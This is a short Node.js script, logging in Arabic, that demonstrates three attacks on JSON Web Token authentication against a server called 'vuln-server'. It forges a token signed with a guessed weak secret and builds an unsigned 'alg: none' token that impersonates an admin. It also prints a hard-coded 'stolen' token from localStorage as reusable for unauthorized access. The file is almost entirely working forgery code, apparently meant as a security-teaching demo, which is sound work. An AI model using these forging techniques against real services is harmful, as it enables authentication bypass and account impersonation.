const jwt = require('jsonwebtoken');

function weakSecretAttack() {
  console.log('--- هجوم: سر توقيع ضعيف ---');

  const secret = 'weaksecret';
  const payload = {
    sub: '12345',
    email: 'attacker@example.com',
    name: 'Attacker',
    iss: 'vuln-server',
    aud: 'vuln-client'
  };

  const token = jwt.sign(payload, secret, { algorithm: 'HS256' });
  console.log('تم إنشاء توكن مزوّر:', token);

  return token;
}

function algorithmNoneAttack() {
  console.log('\n--- هجوم: alg = "none" ---');

  const payload = {
    sub: '12345',
    email: 'admin@example.com',
    name: 'Admin',
    iss: 'vuln-server',
    aud: 'vuln-client'
  };

  const header = { alg: 'none', typ: 'JWT' };
  const encodedHeader = Buffer.from(JSON.stringify(header)).toString('base64url');
  const encodedPayload = Buffer.from(JSON.stringify(payload)).toString('base64url');

  const noneToken = encodedHeader + '.' + encodedPayload + '.';
  console.log('تم إنشاء توكن بدون توقيع:', noneToken);

  return noneToken;
}

function tokenTheftSimulation() {
  console.log('\n--- محاكاة: سرقة توكن ---');

  const stolenToken = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NSIsImVtYWlsIjoidXNlckBleGFtcGxlLmNvbSIsIm5hbWUiOiJKb2huIERvZSIsImlhdCI6MTUxNjIzOTAyMn0.fake_signature_here';

  console.log('توكن مسروق من localStorage (مثال):', stolenToken);
  console.log('⚠️ يمكن إعادة استخدام هذا التوكن للوصول غير المصرح به');

  return stolenToken;
}

console.log('بدء عرض هجمات الاختراق على الخادم الضعيف\n');
weakSecretAttack();
algorithmNoneAttack();
tokenTheftSimulation();
console.log('\nانتهاء عرض الهجمات');
